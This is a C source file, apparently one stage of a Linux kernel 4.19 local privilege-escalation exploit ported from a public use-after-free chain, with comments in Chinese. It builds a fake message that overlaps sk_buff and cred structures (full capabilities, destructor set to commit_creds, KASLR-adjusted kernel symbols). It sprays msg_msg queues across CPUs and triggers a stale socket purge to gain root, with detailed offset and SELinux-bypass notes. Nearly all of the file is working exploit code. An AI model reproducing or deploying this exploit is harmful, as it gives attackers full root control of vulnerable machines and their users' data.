/* land_cred.c — 提权落地：msg_msg fake skb+cred（V4bel/UAR 移植）
 *
 * 链（full_build_fake_message + full_spray + stale purge）：
 *   1. msg_msg(48+464=512B) 文本区 fake@184 = 对象+232 = fclone skb2 起点。
 *      fake 既是 sk_buff（destructor@0x60=commit_creds，users@0xe4=1，
 *      head@0xd0=0，fclone 字节@0x8e 由 user_ns 指针 byte6=0xff 天然
 *      使 fclone=3 → kfree_skbmem 走 CLONE 分支，fclone_ref@464=2→1
 *      不释放对象）又是 cred（usage=3，caps=0x3fffffffff，
 *      security@0x78=FAKE_TSEC，user/user_ns/group_info=静态符号）。
 *   2. 40 queues × 32 msgs 分 4 CPU spray。
 *   3. connect(victim, AF_UNSPEC) stale purge → 遍历悬挂树
 *      rb_first→rb_erase→kfree_skb(fake) → skb_release_head_state
 *      → destructor(fake)=commit_creds(fake as cred) → root。
 *
 * 4.19 重叠对账（skb=cred 同基址）：
 *   +0x00 rb_parent_color/usage+uid = 3（rb 根 parent=0 安全）
 *   +0x58 _skb_refdst/session_keyring 区 = 0（dst_drop 安全）
 *   +0x60 destructor/process_keyring = commit_creds
 *   +0x68 sp/thread_keyring = 0（secpath_put(NULL) 安全）
 *   +0x70 _nfct/request_key_auth = 0（nf_conntrack_put(NULL) 安全）
 *   +0x78 nf_bridge/security = FAKE_TSEC（nf_bridge_put 会 atomic_dec
 *         tsec->use=osid 256→255 不归零不 kfree；tsec 在 .data 可写，
 *         不触发 rodata fault。sid=1=SECINITSID_KERNEL 保 SELinux 通行）
 *   +0x8e fclone 位域 = user_ns 指针 byte6=0xff（canonical 必需）
 *         → fclone=3 → kfree_skbmem CLONE 分支（container_of skb2）
 *   +0xe4 users = 1（kfree_skb 进 release）
 *
 * nomerge 适配（本机 slab_nomerge=true）：skbuff_fclone_cache(468→512)
 * 与 kmalloc-512 不互重占（Ubuntu 上游靠 merge）。两条路径：
 *   路径 A（merge 可用时）：msg 直接重占 fclone 槽 —— 上游原链。
 *   路径 B（nomerge）：msg 重占 B head（kmalloc-512），shinfo.frag_list
 *   指向 fake skb 需 msg 绝对地址 —— 留 uar_land_cred_ex 接口真机调优。
 */
#include "uar.h"
#include "zyb419_syms.h"
#include <sys/ipc.h>
#include <sys/msg.h>

#define MSG_TEXT_SIZE       464U
#define MSG_FAKE_OFF        184U
#define MSG_QUEUES          40U
#define MSG_PER_QUEUE       32U
#define MSG_FCLONE_REF_OFF  416U   /* text 内偏移 = 对象+464 */

struct fake_msg {
    long mtype;
    unsigned char text[MSG_TEXT_SIZE];
};

static void put_u32(unsigned char *p, unsigned off, uint32_t v)
{
    memcpy(p + off, &v, 4);
}

static void put_u64(unsigned char *p, unsigned off, uint64_t v)
{
    memcpy(p + off, &v, 8);
}

/* 4.19 布局 fake skb+cred（upstream full_build_fake_message 等价） */
static void build_fake_message(struct fake_msg *m, uint64_t slide)
{
    const size_t F = MSG_FAKE_OFF;
    const uint64_t all_caps = 0x3fffffffffULL; /* CAP_FULL_SET */
    uint64_t commit_creds = uar_sym(UAR_SYM_COMMIT_CREDS, slide);
    uint64_t root_user    = uar_sym(UAR_SYM_ROOT_USER, slide);
    uint64_t init_user_ns = uar_sym(UAR_SYM_INIT_USER_NS, slide);
    uint64_t init_groups  = uar_sym(UAR_SYM_INIT_GROUPS, slide);
    uint64_t fake_tsec    = uar_sym(UAR_SYM_FAKE_TSEC, slide);

    if (!commit_creds || !root_user || !init_user_ns || !init_groups ||
        !fake_tsec) {
        UAR_LOG("符号重定位失败");
        memset(m, 0, sizeof(*m));
        m->mtype = 1;
        return;
    }
    memset(m, 0, sizeof(*m));
    m->mtype = 1;

    put_u64(m->text, F + 0x00, 3ULL);            /* usage=3, uid=0 */
    put_u64(m->text, F + 0x38, all_caps);        /* cap_permitted */
    put_u64(m->text, F + 0x40, all_caps);        /* cap_effective */
    put_u64(m->text, F + 0x48, all_caps);        /* cap_bset */
    put_u64(m->text, F + 0x60, commit_creds);    /* destructor & process_keyring */
    put_u64(m->text, F + 0x78, fake_tsec);       /* nf_bridge & security */
    put_u64(m->text, F + 0x80, root_user);       /* len & user */
    put_u64(m->text, F + 0x88, init_user_ns);    /* data_len/user_ns（byte6=0xff=fclone=3） */
    put_u64(m->text, F + 0x90, init_groups);     /* headers_start & group_info */
    put_u32(m->text, F + 0xe4, 1U);              /* skb.users */
    put_u32(m->text, MSG_FCLONE_REF_OFF, 2U);    /* fclone_ref=2 → 不释放 */
}

static int g_msq[MSG_QUEUES];
static int g_msq_made;

static int create_queues(void)
{
    g_msq_made = 0;
    for (unsigned i = 0; i < MSG_QUEUES; i++) {
        g_msq[i] = msgget(IPC_PRIVATE, IPC_CREAT | 0600);
        if (g_msq[i] < 0)
            break;
        g_msq_made++;
    }
    return g_msq_made ? 0 : -1;
}

static int spray_messages(uint64_t slide, unsigned first_queue,
                          unsigned count)
{
    struct fake_msg m;
    unsigned sent = 0;

    build_fake_message(&m, slide);
    for (unsigned i = 0; i < count; i++) {
        unsigned q = first_queue + i / MSG_PER_QUEUE;
        if (q >= (unsigned)g_msq_made)
            break;
        if (msgsnd(g_msq[q], &m, sizeof(m.text), IPC_NOWAIT) != 0)
            break;
        sent++;
    }
    UAR_LOG("msg spray: %u/%u (queues=%d)", sent, count, g_msq_made);
    return sent ? 0 : -1;
}

int uar_land_cred(void)
{
    struct sockaddr unspec = { .sa_family = AF_UNSPEC };

    UAR_LOG("land 路径 A（upstream 等价）：fake msg → stale purge");
    if (g_state.stage < 2 || g_victim_fd < 0) {
        UAR_LOG("前置未完成（需 leak + race victim），跳过");
        return -1;
    }

    if (create_queues() < 0) {
        UAR_LOG("msgget 失败: %s", strerror(errno));
        return -1;
    }
    /* 4 CPU × 308 条（10 queues × 32 ≈ 320/组） */
    for (unsigned cpu = 0; cpu < 4; cpu++) {
        uar_pin_cpu((int)cpu);
        if (spray_messages(g_kaslr_slide, cpu * 10U, 308U) < 0)
            UAR_LOG("CPU %u spray 不足（继续）", cpu);
    }

    /* final natural V stale purge → rb_first(悬挂树) → kfree_skb(fake)
     * → destructor=commit_creds(fake as cred) */
    if (connect(g_victim_fd, &unspec, sizeof(unspec)) != 0)
        UAR_LOG("stale purge: %s（继续检查 uid）", strerror(errno));

    if (getuid() == 0 && geteuid() == 0) {
        g_state.stage = 3;
        UAR_LOG("ROOT 达成 uid=0 euid=0");
        return 0;
    }
    UAR_LOG("路径 A 未命中（uid=%d euid=%d）", getuid(), geteuid());
    UAR_LOG("nomerge 环境预期：fclone 与 kmalloc-512 不互重占，"
            "需真机调优路径 B（msg 重占 B head + shinfo.frag_list）"
            "或接 e 的 kwrite 原语走 74 项 cred 直写");
    return -1;
}
